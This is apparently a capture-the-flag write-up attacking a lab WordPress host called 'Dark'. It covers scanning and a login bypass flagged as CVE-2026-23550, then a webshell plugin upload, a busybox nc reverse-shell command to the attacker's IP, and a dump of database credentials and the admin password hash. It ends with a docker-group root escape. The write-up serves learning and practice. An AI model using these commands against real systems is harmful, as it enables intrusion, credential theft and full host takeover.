# Dark - Write Up
You have been hired to perform a penetration test on a single host in a company's network. Your task is to identify all vulnerabilities and demonstrate impact to the client by elevating your privileges to root.

The client has provided you with VPN access to the network, but no additional details.

## Network Scan

```bash
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 a2:fa:00:85:4c:0d:97:79:7b:46:e4:86:1b:18:72:19 (ECDSA)
|_  256 ea:8d:af:2f:ec:15:d9:32:c0:94:6f:09:03:49:60:36 (ED25519)
80/tcp open  http    Apache httpd 2.4.52 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-generator: WordPress 6.0
|_http-title: Dark &#8211; Just another WordPress site
|_http-favicon: Unknown favicon MD5: 000BF649CC8F6BF27CFB04D1BCDCD3C7
|_http-server-header: Apache/2.4.52 (Ubuntu)
| http-robots.txt: 1 disallowed entry 
|_/wp-admin/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

## Web Enumeration

As the website is running wordpress i will being with using WP-Scan. However this absolutley bomburst me with vulnerabities etc none of which seemed very relevant. After this i ran `nuclei` and began digging though the much easier list of potential attack paths.

```bash
$ nuclei -u http://10.1.84.162           

/...SNIP.../

[wp-user-enum:usernames] [http] [low] http://10.1.84.162/wp-json/wp/v2/users/ ["streetcoderadmin"]
[INF] Skipped 10.1.84.162:4040 from target list as found unresponsive permanently: cause="port closed or filtered" address=10.1.84.162:4040 chain="connection refused; got err while executing https://10.1.84.162:4040/jobs/?\"'><script>alert(document.domain)</script>"
[INF] Skipped 10.1.84.162:5814 from target list as found unresponsive permanently: Get "https://10.1.84.162:5814/autopass": cause="port closed or filtered" address=10.1.84.162:5814 chain="connection refused"
[wordpress-user-enum] [http] [info] http://10.1.84.162/?author=1 ["author/streetcoderadmin"]
[CVE-2026-23550] [http] [high] http://10.1.84.162/api/modular-connector/login/goyhq/?origin=mo&type=foo
[wordpress-click2shell] [http] [high] http://10.1.84.162/wp-admin/js/theme.js
[wp-links-opml:version] [http] [info] http://10.1.84.162/wp-links-opml.php ["6.0"]
[wordpress-xmlrpc-detect] [http] [info] http://10.1.84.162/xmlrpc.php
[wordpress-rdf-user-enum] [http] [info] http://10.1.84.162/feed/rdf/ ["streetcoderadmin"]
[http-missing-security-headers:referrer-policy] [http] [info] http://10.1.84.162
[http-missing-security-headers:content-security-policy] [http] [info] http://10.1.84.162
[http-missing-security-headers:permissions-policy] [http] [info] http://10.1.84.162
[http-missing-security-headers:x-frame-options] [http] [info] http://10.1.84.162
[http-missing-security-headers:x-permitted-cross-domain-policies] [http] [info] http://10.1.84.162
```

As i began sifting throug this clicking on links etc i visitied the link marked as `CVE-2026-23550` which literally logged me in as the identified user `streetcoderadmin`.

<img width="2551" height="1233" alt="image" src="https://github.com/user-attachments/assets/324ea2cf-dbd7-427a-9a74-95fe7c66069c" />

From here i begin looking for potential ways to gain a reverse shell and think the only way is by a wordpress plugin upload.

And finally are messing around with PHP files for far to long i manage to gain RCE. The plugin i used was found here.

https://github.com/XK3NF4/webshell-plugin-wordpress

I then used `busybox` and `nc` to gain a reverse shell.

`http://10.1.84.162/wp-content/plugins/wp_webshell/wp_webshell.php?cmd=busybox%20nc%2010.200.115.136%204444%20-e%20sh`

```bash
$ penelope -p 4444         
[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 10.0.2.15 • 10.200.115.136
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => dark 10.1.84.162 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/baz/.penelope/sessions/dark~10.1.84.162-Linux-x86_64/2026_12_08-01_08_03-380-www-data(33).log
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@dark:/var/www/172_16_1_84_/public/wp-content/plugins/wp_webshell$ 
```

## Privilege Escalation

Initially i find myself in a docker container. So my first steps are to either find valid credentials for SSH on the actual target. Locate any mounted filesystem dirs (If i get root in the container i can create a SUID bash shell in the container and use it on the host). Or i need to find a docker escape vulnerabiltiy.

As this is wordpress, the first file to inspect is always `wp-config.php` which reveals credentials for the database.

```bash
// ** Database settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define( 'DB_NAME', 'wp60' );

/** Database username */
define( 'DB_USER', 'wp60user' );

/** Database password */
define( 'DB_PASSWORD', 'ChangeThis_DBPassword_123!' );

/** Database hostname */
define( 'DB_HOST', 'localhost' );

/** Database charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8mb4' );

/** The database collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );
```
Taking a look in the DB we find the password hash for the user `streetcoderadmin`

```bash
www-data@dark:/var/www/172_16_1_84_/public$ mysql -u wp60user -p
Enter password: 

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| wp60               |
+--------------------+
2 rows in set (0.000 sec)

MariaDB [(none)]> use wp60;

Database changed
MariaDB [wp60]> show tables;
+-----------------------+
| Tables_in_wp60        |
+-----------------------+
| wp_commentmeta        |
| wp_comments           |
| wp_links              |
| wp_options            |
| wp_postmeta           |
| wp_posts              |
| wp_term_relationships |
| wp_term_taxonomy      |
| wp_termmeta           |
| wp_terms              |
| wp_usermeta           |
| wp_users              |
+-----------------------+
12 rows in set (0.000 sec)

MariaDB [wp60]> select * from wp_users;
+----+------------------+------------------------------------+------------------+----------------------+--------------------+---------------------+-----------------------------------------------+-------------+------------------+
| ID | user_login       | user_pass                          | user_nicename    | user_email           | user_url           | user_registered     | user_activation_key                           | user_status | display_name     |
+----+------------------+------------------------------------+------------------+----------------------+--------------------+---------------------+-----------------------------------------------+-------------+------------------+
|  1 | streetcoderadmin | $P$By0dyWN5vKluY72Xe/IFimzmYjf4gQ/ | streetcoderadmin | admin@yourdomain.com | http://172.16.1.84 | 2026-01-29 09:24:11 | 1796689183:$P$BrNte6czZM3vNC8n/HTaSLAjT9PBiJ1 |           0 | streetcoderadmin |
+----+------------------+------------------------------------+------------------+----------------------+--------------------+---------------------+-----------------------------------------------+-------------+------------------+
1 row in set (0.000 sec)
```

I attempt to crack the hash using hashcat but i am unsuccessful.

In this case Docker of credential hunting was not the intended path, the `www-data` users was in the docker group allowing me to run 1 command to gain root on the container. The root flag was in the root directory.

```bash
www-data@dark:/tmp$ docker run -v /:/mnt --rm -it ubuntu chroot /mnt /bin/sh
Unable to find image 'ubuntu:latest' locally
latest: Pulling from library/ubuntu
07873f573b71: Pull complete 
061e132f6062: Pull complete 
Digest: sha256:a8417def3fc37c2d8cf513fe69ef871d415a45a27847779fae461c5047710edd
Status: Downloaded newer image for ubuntu:latest
# whoami
root
# cd ~/
# ls
root.txt  snap
# cat root.txt
flag{docker-is-fun-0385}
# 
```


